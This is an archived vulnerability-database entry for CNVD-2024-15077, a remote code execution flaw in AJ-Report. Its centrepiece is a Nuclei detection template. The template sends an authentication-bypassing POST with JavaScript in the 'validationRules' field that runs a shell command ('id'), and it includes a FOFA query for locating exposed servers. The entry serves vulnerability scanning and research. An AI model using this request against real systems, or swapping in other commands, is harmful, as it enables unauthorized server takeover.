---
title: 'CNVD-2024-15077: AJ-Report Open Source Data Screen - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: anji-plus
product: AJ-Report Open Source Data Screen
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2024/CNVD-2024-15077.yaml
biupoc_url: https://poc.biu.life/ti/-NiO1iPhSE0GUCb5C491D-HdH3B4up7-RI8Ufs7yrqdCxlfgjSMQyHZmit1UogbSu0ndGkC9tep8QvzaPmNd-e9xwkkKnxujdYg9BwLscs7BkO0GjG_Scu7-KuNEK7xKRQ
references:
- https://github.com/vulhub/vulhub/blob/master/aj-report/CNVD-2024-15077/README.md
- https://pentest-tools.com/vulnerabilities-exploits/aj-report-open-source-data-screen-remote-code-execution-cnvd-2024-15077_22686
- https://s4e.io/tools/aj-report-remote-code-execution-cnvd-2024-15077
- https://vulncheck.com/advisories/aj-report-swagger
- https://github.com/advisories/GHSA-29j3-7mhp-wmwm
- https://github.com/j8agent/CNVD-2024-15077--AJ-Report-RCE--
- https://www.cnblogs.com/Rainy-Day/p/18220776
- https://cloud.tencent.com/developer/article/2450759
- https://github.com/yuebusao/AJ-REPORT-EXPLOIT
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/AJ-Report-%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E4%B8%8E%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-2024-15077.md
---

# CNVD-2024-15077: AJ-Report Open Source Data Screen - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-NiO1iPhSE0GUCb5C491D-HdH3B4up7-RI8Ufs7yrqdCxlfgjSMQyHZmit1UogbSu0ndGkC9tep8QvzaPmNd-e9xwkkKnxujdYg9BwLscs7BkO0GjG_Scu7-KuNEK7xKRQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AJ-Report Open Source Data Screen
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AJ Report The platform can execute commands in the corresponding value of the validationRules parameter through post method, obtain server permissions, and log in to the management background to take over the large screen. If it is used by lawless elements to write reactionary slogans, the harmful consequences will be very serious.

## PoC

```yaml
id: CNVD-2024-15077

info:
  name: AJ-Report Open Source Data Screen - Remote Code Execution
  author: pussycat0x
  severity: high
  description: |
    AJ Report The platform can execute commands in the corresponding value of the validationRules parameter through post method, obtain server permissions, and log in to the management background to take over the large screen. If it is used by lawless elements to write reactionary slogans, the harmful consequences will be very serious.
  reference:
    - https://github.com/wy876/POC/blob/main/AJ-Report%E5%BC%80%E6%BA%90%E6%95%B0%E6%8D%AE%E5%A4%A7%E5%B1%8F%E5%AD%98%E5%9C%A8%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
    - https://github.com/vulhub/vulhub/blob/master/aj-report/CNVD-2024-15077/README.md
  classification:
    cpe: cpe:2.3:a:anji-plus:aj-report:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: anji-plus
    product: aj-report
    fofa-query: title="AJ-Report"
  tags: cnvd,cnvd2024,aj-report,rce,vuln

http:
  - raw:
      - |
        POST /dataSetParam/verification;swagger-ui/ HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
        Content-Type: application/json;charset=UTF-8

        {"ParamName":"","paramDesc":"","paramType":"","sampleItem":"1","mandatory":true,"requiredFlag":1,"validationRules":"function verification(data){a = new java.lang.ProcessBuilder(\"id\").start().getInputStream();r=new java.io.BufferedReader(new java.io.InputStreamReader(a));ss='';while((line = r.readLine()) != null){ss+=line};return ss;}"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "code"
          - "data"
        condition: and

      - type: regex
        part: body
        regex:
          - "uid=([0-9(a-z)]+) gid=([0-9(a-z)]+)"

      - type: status
        status:
          - 200
# digest: 490a0046304402202f49e9dc543047feac31ca1d1b4985897c3cc71a36907512242f5fcad54a888202203f12c94bda51b74730b0f0bd92678cb6c82ab70a54b8371fd48ce9b7c1dad46c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2024-15077-aj-report-open-source-data-screen-remote-code-execution.yaml`](../../pocs/2025/2025_cnvd-2024-15077-aj-report-open-source-data-screen-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2024/CNVD-2024-15077.yaml
- https://github.com/vulhub/vulhub/blob/master/aj-report/CNVD-2024-15077/README.md
- https://pentest-tools.com/vulnerabilities-exploits/aj-report-open-source-data-screen-remote-code-execution-cnvd-2024-15077_22686
- https://s4e.io/tools/aj-report-remote-code-execution-cnvd-2024-15077
- https://vulncheck.com/advisories/aj-report-swagger
- https://github.com/advisories/GHSA-29j3-7mhp-wmwm
- https://github.com/j8agent/CNVD-2024-15077--AJ-Report-RCE--
- https://www.cnblogs.com/Rainy-Day/p/18220776
- https://cloud.tencent.com/developer/article/2450759
- https://github.com/yuebusao/AJ-REPORT-EXPLOIT
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/AJ-Report-%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E4%B8%8E%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-2024-15077.md
